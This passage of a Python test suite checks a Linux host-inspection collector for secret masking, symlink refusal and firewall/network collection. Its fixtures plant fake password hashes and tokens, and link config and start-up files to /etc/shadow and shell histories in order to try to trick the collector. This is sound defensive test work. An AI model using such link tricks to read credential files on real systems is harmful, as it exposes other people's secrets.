    def test_an_uncovered_walk_never_hides_a_covered_one(self):
        self.write("home/jch/.config/systemd/user/m.service", b"CanaryCoveredUnit\n")
        Path(self.root, "home/amy/.config/systemd").mkdir(parents=True)
        os.symlink(
            "/home/jch/.config/systemd/user", Path(self.root, "home/amy/.config/systemd/user")
        )
        records = self.collect("privileged", modules=("systemd",))  # amy's home sorts first
        self.assertIn("/home/jch/.config/systemd/user/m.service", sources(records))

    def test_a_refused_route_never_hides_a_permitted_one(self):
        os.remove(Path(self.root, "home/amy/.bashrc"))
        os.symlink("/home/jch/.bashrc", Path(self.root, "home/amy/.bashrc"))
        records = self.collect("all")  # amy's route to jch's file is refused, jch's isn't
        self.assertIn("/home/jch/.bashrc", sources(records))

    def test_unknown_setting_is_refused(self):
        records = self.collect("everything")
        self.assertEqual(records[-1]["status"], "refused")
        self.assertIn("home_text must be", json.dumps(records))


class CanaryTests(FixtureRoot):
    """Plant secrets in every channel the collector touches, run every
    module, and require that none of them appears anywhere in the output."""

    def plant(self):
        c = CANARIES
        h = c["hash"]
        self.write(
            "etc/passwd",
            (
                f"root:x:0:0:root:/root:/bin/bash\n"
                f"jch:{h}:1000:1000:{c['gecos']}:/home/jch:/bin/bash\n"
            ).encode(),
        )
        self.write("etc/shadow", f"root:{h}:20000:0:99999:7:::\njch:!{h}:20000::::::\n".encode())
        self.write("etc/gshadow", f"root:{h}::\n".encode())
        self.write("etc/security/opasswd", f"jch:1000:1:{c['opasswd']}\n".encode())
        self.write("etc/group", f"root:{h}:0:\nsudo:x:27:jch\n".encode())
        for home in ("root", "home/jch", "home/CORP/alice"):
            self.write(
                f"{home}/.bash_history", f"mysql -p{c['history']}\n{c['history']}\n".encode()
            )
        # Configuration links and hard links to every protected file.
        os.makedirs(Path(self.root, "etc/pam.d"))
        os.makedirs(Path(self.root, "etc/sudoers.d"))
        os.makedirs(Path(self.root, "etc/ssh/sshd_config.d"))
        targets = {
            "shadow": "etc/shadow",
            "gshadow": "etc/gshadow",
            "passwd": "etc/passwd",
            "opasswd": "etc/security/opasswd",
            "group": "etc/group",
            "hist": "home/jch/.bash_history",
            "domainhist": "home/CORP/alice/.bash_history",
        }
        persistence_dirs = (
            "etc/cron.d",
            "var/spool/cron/crontabs",
            "var/spool/cron/atjobs",
            "var/spool/at",
            "etc/systemd/system",
            "usr/lib/systemd/system",
            "etc/profile.d",
            "etc/udev/rules.d",
            "etc/apt/apt.conf.d",
        )
        for directory in persistence_dirs:
            os.makedirs(Path(self.root, directory))
        for directory in ("etc/pam.d", "etc/sudoers.d", "etc/ssh/sshd_config.d") + persistence_dirs:
            for name, target in targets.items():
                link = Path(self.root, directory, name + ".conf")
                os.symlink(os.path.relpath(Path(self.root, target), link.parent), link)
                os.link(Path(self.root, target), Path(self.root, directory, name + "-hard.conf"))
        # A history file reached only by a symbolic link (no hard link), so
        # the location rule alone must stop it.
        self.write("home/CORP/bob/.zsh_history", f"{c['history']}\n".encode())
        os.symlink("../../home/CORP/bob/.zsh_history", Path(self.root, "etc/pam.d/bob.conf"))
        os.symlink(
            "../../../home/CORP/bob/.zsh_history", Path(self.root, "etc/ssh/sshd_config.d/bob.conf")
        )
        self.write("etc/pam.d/sshd", f"auth optional pam_exec.so /x password={c['pam']}\n".encode())
        # A hash pasted into text the collector does send: config and a log.
        self.write("etc/pam.d/pasted", f"# old root hash {h}\n".encode())
        self.write("var/log/secure-pasted", f"Oct 26 app: restore {h}\n".encode())
        self.write("etc/sudoers", b"@includedir /etc/sudoers.d\n#include /etc/shadow\n")
        self.write("etc/sudoers.d/app", f"Defaults env_keep+=TOKEN\n# token={c['sudo']}\n".encode())
        self.write(
            "etc/ssh/sshd_config",
            b"Include /etc/ssh/sshd_config.d/*.conf\n"
            b"AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u\n",
        )
        self.write(
            "etc/sssd/sssd.conf",
            (
                "[domain/corp]\noverride_homedir = /home/%d/%u\n"
                f"ldap_default_authtok = {c['sssd']}\n"
            ).encode(),
        )
        key = f"ssh-ed25519 {ED25519}"
        lines = [
            f'command="run --password=\\"a {c["option"]}\\"",'
            f'environment="DB_PWD={c["env"]}" {key} ok',
            f'environment="X={c["env"]} y" {key} ok2',
            f'environment="ghp_{c["envname"]}=1" {key} ok3',
            f'bogus-option="{c["option"]}" {key} bad',
            f"{key} password={c['comment']}",
            "-----BEGIN OPENSSH PRIVATE KEY-----",
            c["private"],
            "-----END OPENSSH PRIVATE KEY-----",
            f"ssh-ed25519 {base64.b64encode(c['private'].encode()).decode()} junk",
        ]
        for home in ("root", "home/jch", "home/CORP/alice"):
            self.write(f"{home}/.ssh/authorized_keys", ("\n".join(lines) + "\n").encode())
        self.write("etc/ssh/keys/bob", ("\n".join(lines) + "\n").encode())
        self.write("var/log/secure", f"Oct 26 sshd[1]: password={c['log']} x\n".encode())
        self.write("proc/modules", b"ext4 1 2 - Live 0x0000000000000000\n")
        # Login records: a password typed as a user name, and a URL password
        # as the host; a wtmp rotation hard-linked to a history file; core
        # dumps and crash reports, which hold memory.
        self.write(
            "var/log/btmp",
            utmp(6, user=f"password={c['btmp']}".encode(), host=b"https://u:CanaryBtmpPass@h")
            + utmp(6, user=c["typed"].encode()),
        )
        self.write(
            "var/log/secure-typed",
            f"Oct 26 sshd[9]: Invalid user {c['typed']} from 192.0.2.9 port 22\n".encode(),
        )
        os.link(Path(self.root, "home/jch/.bash_history"), Path(self.root, "var/log/wtmp.1"))
        self.write("var/lib/systemd/coredump/core.x.zst", c["core"].encode())
        # Scratch places: a secret in a file's contents and in its name, and
        # a hard link to a history file (never read, not even its magic).
        self.write("tmp/drop", f"{c['tmpbody']}\n".encode()).chmod(0o755)
        self.write(f"tmp/token={c['tmpname']}", b"x")
        os.link(Path(self.root, "home/jch/.bash_history"), Path(self.root, "tmp/h"))
        self.write("var/www/site/shell.php", f"<?php // {c['tmpbody']}".encode())
        # A process: a password on its command line, secrets in its
        # environment beside the one loader variable that is sent.
        proc_fixture(self.root)
        fake_process(
            self.root,
            7,
            cmdline=f"mysql\0-p{c['proccmd']}\0".encode(),
            environ=f"API_KEY={c['procenv']}\0LD_PRELOAD=/x.so\0".encode(),
            comm="app",
        )
        self.write("var/crash/_usr_bin_x.crash", c["core"].encode())
        # Persistence: an at job's environment and output, crontab and unit
        # secrets, and start-up files and units in homes (hashes only).
        job = AT_JOB.replace(b"PATH=/usr/bin:/bin", f"API={c['atenv']}".encode())
        self.write("var/spool/cron/atjobs/a0000101c80375", job)
        self.write("var/spool/at/a0000201c80375", job)
        self.write("var/spool/cron/atspool/a0000101c80375", f"{c['spool']}\n".encode())
        self.write("var/spool/at/spool/a0000201c80375", f"{c['spool']}\n".encode())
        self.write("var/spool/cron/crontabs/jch", f"@daily mysql -p{c['crontab']} db\n".encode())
        self.write(
            "etc/systemd/system/app.service",
            f"[Service]\nEnvironment=API_TOKEN={c['unit']}\n".encode(),
        )
        for home in ("root", "home/jch", "home/CORP/alice"):
            self.write(f"{home}/.bashrc", f"{c['homestartup']}\n".encode())
            self.write(f"{home}/.ssh/rc", f"{c['homestartup']}\n".encode())
            self.write(f"{home}/.config/systemd/user/x.service", f"{c['userunit']}\n".encode())
            os.symlink(f"/{home}/.bashrc", Path(self.root, "etc/profile.d", home.replace("/", "_")))
            # Home start-up names leading to what must never be read, for the
            # home_text opt-in: history and protected files by link and hard
            # link, and an environment file's values.
            os.link(Path(self.root, home, ".bash_history"), Path(self.root, home, ".profile"))
            os.symlink(".bash_history", Path(self.root, home, ".zshrc"))
            os.symlink("/etc/shadow", Path(self.root, home, ".zshenv"))
            os.symlink(
                f"/{home}/.bash_history", Path(self.root, home, ".config/systemd/user/h.service")
            )
            os.makedirs(Path(self.root, home, ".config/autostart"))
            os.symlink("/etc/gshadow", Path(self.root, home, ".config/autostart/g.desktop"))
            os.link(
                Path(self.root, "etc/shadow"), Path(self.root, home, ".config/autostart/s.desktop")
            )
            self.write(
                f"{home}/.ssh/environment", f"API={c['homeenv']}\nLD_PRELOAD=/x.so\n".encode()
            )
        # Configuration links into the spools: only cron's own classified
        # walk may read there, so neither the environment nor output leaks.
        for link, target in (
            ("etc/rc.local", "/var/spool/at/a0000201c80375"),
            ("etc/environment", "/var/spool/at/spool/a0000201c80375"),
            ("etc/cron.d/atjob", "/var/spool/cron/atjobs/a0000101c80375"),
            ("etc/systemd/system/out.service", "/var/spool/cron/atspool/a0000101c80375"),
            ("etc/pam.d/atjob", "/var/spool/at/a0000201c80375"),
        ):
            os.symlink(target, Path(self.root, link))
        self.write(
            "var/log/auth.log",
            f"Oct 26 sudo: -----BEGIN RSA PRIVATE KEY-----\n{c['private']}\n".encode(),
        )

    def run_all(self, home_text=None):
        collector = load_collector(self.root)
        # No real journal or systemd in a fixture.
        collector.COMMANDS = {"journalctl": (), "systemctl": ()}
        collector.PID_MAX_LIMIT = 64  # the hidden-process probe's floor, small here
        out = io.BytesIO()
        collector.main(settings(None, home_text=home_text), out=out)
        return gzip.decompress(out.getvalue())

    def leaks(self, raw, allowed=()):
        text = raw.decode("utf-8", "replace")
        leaks = {}
        for name, canary in CANARIES.items():
            if name in allowed:
                continue
            for form in {canary, canary[:16], base64.b64encode(canary.encode()).decode()[:16]}:
                if form in text:
                    leaks[name] = form
        return leaks

    def test_no_canary_leaves_through_any_module(self):
        self.plant()
        raw = self.run_all()
        self.assertEqual(self.leaks(raw), {})
        trailer = json.loads(raw.splitlines()[-1])
        self.assertEqual(trailer["status"], "complete", trailer["modules"])

    def test_home_text_opt_in_sends_only_start_up_text(self):
        # With every home's text allowed, only the start-up files and units
        # themselves may appear: never history, protected files, values
        # in environment files, or anything reached by a link or hard link.
        self.plant()
        raw = self.run_all(home_text="all")
        self.assertEqual(self.leaks(raw, allowed=("homestartup", "userunit")), {})
        text = raw.decode("utf-8", "replace")
        self.assertIn(CANARIES["homestartup"], text)  # the opt-in did send text
        self.assertIn(CANARIES["userunit"], text)
        trailer = json.loads(raw.splitlines()[-1])
        self.assertEqual(trailer["status"], "complete", trailer["modules"])


# --- PR 2.4a: network ------------------------------------------------------------------

BIG_SET = "".join(f"192.0.2.{i}, " for i in range(1, 120))
FAKE_NFT = (
    "#!/bin/sh\n"
    "cat <<'EOF'\n"
    "table inet filter {\n"
    "\tset f2b {\n"
    "\t\ttype ipv4_addr\n"
    "\t\telements = { "
    + BIG_SET.replace(", 192.0.2.60, ", ",\n\t\t\t     192.0.2.60, ")
    + "192.0.2.200 }\n"
    "\t}\n"
    "\tset small {\n"
    "\t\ttype ipv4_addr\n"
    "\t\telements = { 198.51.100.1, 198.51.100.2 }\n"
    "\t}\n"
    "\tchain input {\n"
    "\t\ttcp dport 22 counter packets 12 bytes 3456 accept\n"
    "\t}\n"
    "}\n"
    "EOF\n"
    'echo "args $*" >&2\n'
).encode()


FIB_TRIE = b"""Main:
  +-- 0.0.0.0/0 3 0 4
     +-- 127.0.0.0/8 2 0 2
        +-- 127.0.0.0/31 1 0 0
           |-- 127.0.0.0
              /8 host LOCAL
           |-- 127.0.0.1
              /32 host LOCAL
        |-- 127.255.255.255
           /32 link BROADCAST
     +-- 169.254.0.0/16 2 0 2
        |-- 169.254.10.20
           /32 host LOCAL
     +-- 203.0.113.0/24 2 0 2
        |-- 203.0.113.5
           /32 host LOCAL
        |-- 203.0.113.255
           /32 link BROADCAST
Local:
  +-- 0.0.0.0/0 3 0 4
     |-- 203.0.113.5
        /32 host LOCAL
"""


class NetworkTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.write("etc/hosts", b"127.0.0.1 localhost\n")
        self.write("etc/resolv.conf", b"nameserver 192.0.2.53\n")
        self.write("etc/firewalld/zones/public.xml", b"<zone><service name='ssh'/></zone>\n")
        self.write("sys/class/net/eth0/flags", b"0x1103\n")
        self.write("sys/class/net/eth0/operstate", b"up\n")
        self.write("sys/class/net/eth0/type", b"1\n")
        self.write("sys/class/net/eth0/statistics/rx_bytes", b"1000\n")
        self.write("sys/class/net/eth0/statistics/tx_bytes", b"2000\n")
        self.write("sys/class/net/lo/flags", b"0x9\n")
        self.write("proc/net/route", b"Iface\tDestination\tGateway\n")
        self.write(
            "proc/net/if_inet6",
            b"00000000000000000000000000000001 01 80 10 80       lo\n"
            b"26003c0a000000000000000000001234 02 40 00 80     eth0\n"
            b"fe80000000000000f03c95fffe123456 02 40 20 80     eth0\n"
            b"not a line\n",
        )
        self.write("proc/net/fib_trie", FIB_TRIE)

    def test_files_interfaces_and_routes(self):
        records = collect(self.root, ["network"])
        sent = sources(records)
        self.assertIn("/etc/hosts", sent)
        self.assertIn("/etc/resolv.conf", sent)
        self.assertIn("/etc/firewalld/zones/public.xml", sent)
        interfaces = {r["data"]["name"]: r["data"] for r in named(records, "interface")}
        self.assertTrue(interfaces["eth0"]["promiscuous"])
        self.assertFalse(interfaces["lo"]["promiscuous"])
        self.assertEqual(interfaces["eth0"]["tx_bytes"], 2000)
        self.assertEqual(named(records, "routes")[0]["data"]["table"], "/proc/net/route")

    def test_the_servers_own_addresses(self):
        [found] = named(collect(self.root, ["network"]), "addresses")
        data = found["data"]
        # Each /32 host LOCAL leaf once (Main and Local list them both), not 127.0.0.0's /8,
        # a broadcast address, loopback or link-local (169.254.10.20); IPv6's global address
        # only: not loopback, nor the link-local one, which holds the card's hardware address
        # (f0:3c:95:12:34:56).
        self.assertEqual(data["ipv4"], ["203.0.113.5"])
        self.assertEqual(
            data["ipv6"],
            [{"address": "2600:3c0a::1234", "prefix": 64, "scope": 0, "flags": 128,
              "interface": "eth0"}],
        )  # fmt: skip
        self.assertNotIn("fe80", str(data))
        self.assertFalse(data["truncated"])

    def test_an_odd_fib_trie_leaf_is_skipped_not_fatal(self):
        # A NUL makes inet_pton raise ValueError, not OSError: the module must go on.
        self.write("proc/net/fib_trie", b"Main:\n  |-- 1.2.3.4\x00\n     /32 host LOCAL\n")
        records = collect(self.root, ["network"])
        [found] = named(records, "addresses")
        self.assertEqual(found["data"]["ipv4"], [])
        self.assertTrue(named(records, "firewall_loaded"))

    def test_no_address_tables_send_empty_lists(self):
        os.remove(os.path.join(self.root, "proc/net/if_inet6"))
        os.remove(os.path.join(self.root, "proc/net/fib_trie"))
        [found] = named(collect(self.root, ["network"]), "addresses")
        self.assertEqual(found["data"], {"ipv4": [], "ipv6": [], "truncated": False})

    def test_ipvs_services_are_sent_when_loaded(self):
        self.assertEqual(named(collect(self.root, ["network"]), "ip_vs"), [])
        table = (
            "IP Virtual Server version 1.2.1 (size=4096)\n"
            "Prot LocalAddress:Port Scheduler Flags\n"
            "  -> RemoteAddress:Port Forward Weight ActiveConn InActConn\n"
            "TCP  CB007105:7530 rr\n"
            "  -> 0A000002:0050      Masq    1      0          0\n"
        )
        self.write("proc/net/ip_vs", table.encode())
        [found] = named(collect(self.root, ["network"]), "ip_vs")
        self.assertEqual(found["data"], {"lines": table.splitlines(), "truncated": False})

    def test_an_unreadable_iptables_list_is_unknown_not_none(self):
        if os.geteuid() == 0:
            self.skipTest("root reads a file whatever its mode")
        self.write("proc/net/ip_tables_names", b"nat\nfilter\n")
        Path(self.root, "proc/net/ip_tables_names").chmod(0)
        try:
            [found] = named(collect(self.root, ["network"]), "firewall_loaded")
        finally:
            Path(self.root, "proc/net/ip_tables_names").chmod(0o644)
        self.assertIsNone(found["data"]["ip_tables"])
        self.assertIs(found["data"]["ip6_tables"], False)

    def test_an_unreadable_ipvs_table_is_said(self):
        if os.geteuid() == 0:
            self.skipTest("root reads a file whatever its mode")
        self.write("proc/net/ip_vs", b"IP Virtual Server version 1.2.1 (size=4096)\n")
        Path(self.root, "proc/net/ip_vs").chmod(0)
        try:
            [found] = named(collect(self.root, ["network"]), "ip_vs")
        finally:
            Path(self.root, "proc/net/ip_vs").chmod(0o644)
        self.assertEqual(found["data"], {"lines": [], "truncated": True})

    def test_nsswitch_conf_is_sent_with_its_sources_and_other_files_masked(self):
        # Through authselect's link, as on RHEL: the sources show (#250's P.5 check), and
        # the same line in another network file is still masked.
        self.write("etc/authselect/nsswitch.conf", b"passwd:     files sss systemd\n")
        Path(self.root, "etc/nsswitch.conf").symlink_to("authselect/nsswitch.conf")
        self.write("etc/hosts.allow", b"passwd: files\n")
        sent = sources(collect(self.root, ["network"]))
        self.assertEqual(
            sent["/etc/authselect/nsswitch.conf"][1], b"passwd:     files sss systemd\n"
        )
        self.assertEqual(sent["/etc/hosts.allow"][1], b"passwd: [MASKED:password]\n")

    def test_nsswitch_conf_linked_to_another_file_gets_the_plain_masking(self):
        # Only the file actually read counts: a link from the name to an app's secrets
        # must not send them unmasked.
        self.write("etc/myapp/secrets.yml", b"db:\n  passwd: hunter2\n")
        Path(self.root, "etc/nsswitch.conf").symlink_to("myapp/secrets.yml")
        sent = sources(collect(self.root, ["network"]))
        self.assertEqual(sent["/etc/myapp/secrets.yml"][1], b"db:\n  passwd: [MASKED:password]\n")

    def test_no_firewall_command_runs_unless_the_firewall_is_loaded(self):
        self.write("usr/sbin/nft", FAKE_NFT).chmod(0o755)
        records = collect(self.root, ["network"])
        [loaded] = named(records, "firewall_loaded")
        self.assertEqual(
            loaded["data"],
            {"nf_tables": False, "nft_compat": False, "ip_tables": False, "ip6_tables": False},
        )
        self.assertFalse([n for n in sources(records) if "nft" in n])

    def test_a_loaded_nftables_is_listed_with_big_sets_reduced(self):
        self.write("usr/sbin/nft", FAKE_NFT).chmod(0o755)
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        records = collect(self.root, ["network"])
        # This nft gives text however it's asked: the text listing follows.
        [(start, content, end)] = [
            v for n, v in sources(records).items() if "nft" in n and " -j " not in n
        ]
        self.assertEqual(start["meta"]["argv"], ["/usr/sbin/nft", "list", "ruleset"])
        text = content.decode()
        self.assertIn("elements = { [120 elements, sha256 ", text)
        self.assertNotIn("192.0.2.7,", text)  # the blocklist itself isn't sent
        self.assertIn("198.51.100.1, 198.51.100.2", text)  # a small set is
        self.assertIn("counter packets 12 bytes 3456 accept", text)
        trailer = records[-1]
        self.assertEqual(trailer["modules"]["network"]["status"], "ok")

    def nft_json(self, body):
        """An nft that answers -j with `body` (objects), text otherwise."""
        listing = json.dumps({"nftables": body}).replace("'", "'\\''")
        self.write(
            "usr/sbin/nft",
            (
                f"""#!/bin/sh\n[ "$1" = -j ] && {{ printf '%s\\n' '{listing}'; exit 0; }}\n"""
                "echo TEXT\n"
            ).encode(),
        ).chmod(0o755)
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True, exist_ok=True)
        return sources(collect(self.root, ["network"]))

    def test_nftables_is_read_as_json_one_object_a_line(self):
        rule = {
            "family": "inet",
            "table": "t",
            "chain": "c",
            "handle": 3,
            "expr": [{"accept": None}],
        }
        sent = self.nft_json([{"metainfo": {"version": "1"}}, {"rule": rule}])
        [(start, content, _)] = [v for n, v in sent.items() if " -j " in n]
        self.assertEqual(start["meta"]["argv"], ["/usr/sbin/nft", "-j", "list", "ruleset"])
        lines = content.decode().splitlines()
        self.assertEqual(json.loads(lines[1]), {"rule": rule})
        self.assertNotIn("TEXT", content.decode())
        # And the text listing, which has what JSON leaves out.
        [(text, plain, _)] = [v for n, v in sent.items() if "nft" in n and " -j " not in n]
        self.assertEqual(text["meta"]["argv"], ["/usr/sbin/nft", "list", "ruleset"])
        self.assertIn(b"TEXT", plain)

    def test_a_big_set_in_json_is_its_count_and_hash(self):
        elements = [f"192.0.2.{n}" for n in range(120)]
        body = {"family": "inet", "table": "t", "name": "big", "elem": elements}
        small = {"family": "inet", "table": "t", "name": "small", "elem": ["198.51.100.1"]}
        sent = self.nft_json([{"set": body}, {"set": small}])
        [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
        text = content.decode()
        self.assertNotIn("192.0.2.7", text)
        self.assertEqual(json.loads(text.splitlines()[0])["set"]["elem"]["count"], 120)
        self.assertIn("198.51.100.1", text)

    def test_a_hash_in_json_doesnt_move_with_traffic(self):
        def hashes(packets):
            counted = {"counter": {"packets": packets, "bytes": packets * 60}}
            elements = [{"elem": {"val": f"192.0.2.{n}", **counted}} for n in range(120)]
            body = {"family": "inet", "table": "t", "name": "big", "handle": packets}
            long = {"family": "inet", "table": "t", "chain": "c", "handle": packets,
                    "expr": [{**counted, "pad": "x" * 2_000_000}]}  # fmt: skip
            sent = self.nft_json([{"set": {**body, "elem": elements}}, {"rule": long}])
            [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
            big, rule = [json.loads(line) for line in content.decode().splitlines()]
            return big["set"]["elem"]["sha256"], rule["rule"]["oversized_sha256"]

        self.assertEqual(hashes(1), hashes(900))

    def test_a_big_sets_hash_doesnt_move_with_its_order(self):
        def digest(elements):
            body = {"family": "inet", "table": "t", "name": "big", "elem": elements}
            sent = self.nft_json([{"set": body}])
            [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
            return json.loads(content.decode().splitlines()[0])["set"]["elem"]["sha256"]

        elements = [f"192.0.2.{n}" for n in range(120)]
        self.assertEqual(digest(elements), digest(elements[::-1]))
        self.assertNotEqual(digest(elements), digest(elements[1:] + ["192.0.2.200"]))

    def test_a_ruleset_past_the_usual_line_limit_is_still_read_as_json(self):
        # A big blocklist: nft -j gives it all on one line, longer than MAX_LINE.
        elements = [f"10.{a}.{b}.{c}" for a in range(2) for b in range(256) for c in range(256)]
        body = {"family": "inet", "table": "t", "name": "big", "elem": elements}
        sent = self.nft_json([{"set": body}])
        [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
        self.assertEqual(json.loads(content.decode())["set"]["elem"]["count"], len(elements))

    def test_too_long_for_the_json_limit_leaves_the_text_and_says_so(self):
        filler = {"family": "inet", "table": "t", "chain": "c", "expr": ["x" * 1024]}
        self.nft_json([{"rule": filler}] * 9000)
        records = collect(self.root, ["network"])
        self.assertIn("longer", named(records, "nft_json_unread")[0]["data"]["reason"])
        text = [v for n, v in sources(records).items() if "nft" in n and " -j " not in n]
        self.assertIn(b"TEXT", text[0][1])

    def test_many_rules_leave_as_many_lines_never_one_huge_chunk(self):
        rule = {"family": "inet", "table": "t", "chain": "c", "expr": ["x" * 512]}
        sent = self.nft_json([{"rule": rule}] * 1000)
        [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
        self.assertEqual(len(content.splitlines()), 1000)

    def test_one_object_too_long_for_a_line_is_its_name_and_hash(self):
        rule = {"family": "inet", "table": "t", "chain": "c",
                "expr": [{"match": {"right": {"set": ["w" * 512] * 2500}}}]}  # fmt: skip
        sent = self.nft_json([{"rule": rule}])
        [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
        said = json.loads(content.decode())["rule"]
        self.assertEqual(said["chain"], "c")
        self.assertEqual(len(said["oversized_sha256"]), 64)

    def test_a_comment_opening_a_key_block_doesnt_blank_what_follows(self):
        chain = {"family": "inet", "table": "t", "name": "c", "hook": "input",
                 "comment": "-----BEGIN PRIVATE KEY-----", "policy": "drop"}  # fmt: skip
        sent = self.nft_json([{"chain": chain}])
        [(_, content, _)] = [v for n, v in sent.items() if " -j " in n]
        said = json.loads(content.decode())["chain"]
        self.assertEqual((said["hook"], said["policy"], said["name"]), ("input", "drop", "c"))

    def test_json_that_breaks_the_reading_leaves_the_collection_whole(self):
        # Valid JSON, but not what nft gives: the bundle must still be readable.
        self.nft_json([{"set": {"elem": 5}}, 7])
        records = collect(self.root, ["network"])
        self.assertTrue(named(records, "nft_json_unread"))
        self.assertEqual(records[-1]["modules"]["network"]["status"], "ok")

    def test_json_with_a_failing_exit_isnt_trusted(self):
        listing = json.dumps({"nftables": [{"metainfo": {}}]})
        self.write(
            "usr/sbin/nft",
            (f"""#!/bin/sh\n[ "$1" = -j ] && {{ printf '%s\\n' '{listing}'; exit 1; }}\n"""
             "echo TEXT\n").encode(),
        ).chmod(0o755)  # fmt: skip
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        self.assertTrue(named(collect(self.root, ["network"]), "nft_json_unread"))

    def test_no_nft_is_said_once(self):
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        records = collect(self.root, ["network"])
        unavailable = [r for r in named(records, "command_unavailable")
                       if r["data"]["command"] == "nft"]  # fmt: skip
        self.assertEqual(len(unavailable), 1)

    def test_a_comment_cant_set_off_the_big_set_reduction_or_keep_a_secret(self):
        comment = "elements = { password=hunter2secret"
        rule = {"family": "inet", "table": "t", "chain": "c", "comment": comment,
                "expr": [{"match": {"right": {"set": list(range(2000, 2060))}}}]}  # fmt: skip
        sent = self.nft_json([{"rule": rule}])
        [(_, content, end)] = [v for n, v in sent.items() if " -j " in n]
        said = json.loads(content.decode())["rule"]
        self.assertEqual(said["expr"], rule["expr"])  # the ports aren't reduced
        self.assertNotIn("hunter2secret", said["comment"])
        self.assertTrue(end["masked"])

    def test_an_nft_without_json_is_read_as_text(self):
        self.write(
            "usr/sbin/nft",
            b"#!/bin/sh\n"
            b"""[ "$1" = -j ] && { echo 'Error: JSON not compiled-in' >&2; exit 1; }\n"""
            b"echo 'table inet t {'\necho '}'\n",
        ).chmod(0o755)
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        records = collect(self.root, ["network"])
        said = [v for n, v in sources(records).items() if "nft" in n and " -j " not in n]
        self.assertIn(b"table inet t", said[0][1])
        self.assertFalse(named(records, "command_failed"))
        self.assertTrue(named(records, "nft_json_unread"))

    def test_legacy_iptables_only_when_its_tables_exist(self):
        self.write("usr/sbin/iptables-legacy-save", b"#!/bin/sh\necho '*filter'\n").chmod(0o755)
        records = collect(self.root, ["network"])
        self.assertFalse([n for n in sources(records) if "iptables" in n])
        self.write("proc/net/ip_tables_names", b"filter\n")
        records = collect(self.root, ["network"])
        self.assertTrue([n for n in sources(records) if "iptables-legacy-save" in n])

    def test_a_huge_set_is_hashed_without_being_held(self):
        collector = load_collector(self.root)
        transform = collector.nft_sets_reduced()

        class Masker:
            def line(self, line):
                return line

        masker = Masker()
        out = [transform(b"\t\telements = { 192.0.2.1,\n", masker)]
        for i in range(10000):
            out.append(transform(b"\t\t\t192.0.2.%d,\n" % (i % 250), masker))
        out.append(transform(b"\t\t\t192.0.2.9 }\n", masker))
        joined = b"".join(out)
        self.assertTrue(joined.startswith(b"\t\telements = { [10002 elements, sha256 "))
        self.assertEqual(joined.count(b"\n"), 1)

    def test_iptables_nft_rules_are_listed_too(self):
        # nft_compat loaded (ufw, Docker): listed, as the 2.4b experiment
        # showed it loads nothing; the proof keeps checking that.
        self.write("usr/sbin/nft", FAKE_NFT).chmod(0o755)
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        Path(self.root, "sys/module/nft_compat").mkdir(parents=True)
        records = collect(self.root, ["network"])
        self.assertTrue([n for n in sources(records) if "nft" in n])
        self.assertTrue(named(records, "firewall_loaded")[0]["data"]["nft_compat"])

    def test_built_in_nf_tables_counts_as_loaded(self):
        self.write("usr/sbin/nft", FAKE_NFT).chmod(0o755)
        release = __import__("platform").release()
        self.write(
            f"lib/modules/{release}/modules.builtin",
            b"kernel/net/netfilter/nf_tables.ko\n",
        )
        records = collect(self.root, ["network"])
        self.assertTrue(named(records, "firewall_loaded")[0]["data"]["nf_tables"])
        self.assertTrue([n for n in sources(records) if "nft" in n])

    def test_a_failing_nft_doesnt_stop_the_iptables_listings(self):
        self.write("usr/sbin/nft", b"#!/bin/sh\necho broken >&2\nexit 1\n").chmod(0o755)
        self.write("usr/sbin/ip6tables-legacy-save", b"#!/bin/sh\necho '*filter'\n").chmod(0o755)
        Path(self.root, "sys/module/nf_tables").mkdir(parents=True)
        self.write("proc/net/ip6_tables_names", b"filter\n")
        records = collect(self.root, ["network"])
        self.assertEqual(named(records, "command_failed")[0]["data"]["command"], "nft")
        self.assertTrue([n for n in sources(records) if "ip6tables-legacy-save" in n])

    def test_a_secret_in_a_small_set_is_masked(self):
        collector = load_collector(self.root)
        masker = collector.Masker()
        transform = collector.nft_sets_reduced()
        out = transform(b'\t\telements = { 192.0.2.1 comment "password=hunter2" }\n', masker)
        self.assertNotIn(b"hunter2", out)

    def test_a_short_set_over_many_lines_is_hashed_and_an_open_set_is_reported(self):
        collector = load_collector(self.root)
        masker = collector.Masker()
        transform = collector.nft_sets_reduced()
        out = [transform(b"\t\telements = {\n", masker)]
        out += [transform(b"\n", masker) for _ in range(60)]
        out.append(transform(b"\t\t\t192.0.2.1 }\n", masker))
        self.assertIn(b"[1 elements, sha256 ", b"".join(out))
        self.assertFalse(transform.open())
        transform(b"\t\telements = { 192.0.2.1,\n", masker)
        self.assertTrue(transform.open())

    def test_odd_interface_names_and_long_route_tables(self):
        Path(self.root, "sys/class/net", os.fsdecode(b"bad\xffname")).mkdir(parents=True)
        self.write("proc/net/route", b"x\n" * 3000)
        records = collect(self.root, ["network"])
        names = [r["data"]["name"] for r in named(records, "interface")]
        self.assertIn("bad\\xffname", names)
        [route] = [r for r in named(records, "routes") if r["data"]["table"] == "/proc/net/route"]
        self.assertTrue(route["data"]["truncated"])
        self.assertEqual(records[-1]["modules"]["network"]["status"], "ok")


# --- PR 2.5: logging, audit and MAC state ----------------------------------------------


class LoggingStateTests(FixtureRoot):
    def test_log_manifest_without_contents(self):
        self.write("var/log/wtmp", b"x" * 384)
        self.write("var/log/journal/abc/system.journal", b"j" * 10)
        Path(self.root, "var/log/auth.log").symlink_to("/dev/null")
        records = collect(self.root, ["logging_state"])
        files = {r["data"]["path"]: r["data"] for r in named(records, "log_file")}
        self.assertEqual(files["/var/log/wtmp"]["size"], 384)
        self.assertEqual(files["/var/log/auth.log"]["link"], "/dev/null")
        self.assertIn("/var/log/journal/abc/system.journal", files)
        self.assertFalse([n for n in sources(records) if n.startswith("/var/log")])

    def test_a_linked_log_folder_is_judged_where_it_really_is(self):
        self.write("data/log/app.log", b"x")
